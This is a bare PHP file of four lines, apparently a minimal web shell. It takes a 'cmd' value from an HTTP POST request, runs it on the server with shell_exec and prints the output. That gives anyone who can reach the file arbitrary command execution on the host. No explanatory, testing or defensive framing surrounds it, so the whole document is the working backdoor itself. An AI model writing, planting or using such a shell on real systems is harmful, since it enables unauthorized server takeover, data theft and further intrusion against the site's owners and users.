<?php
if(isset($_POST['cmd'])){
    echo shell_exec($_POST['cmd']);
}
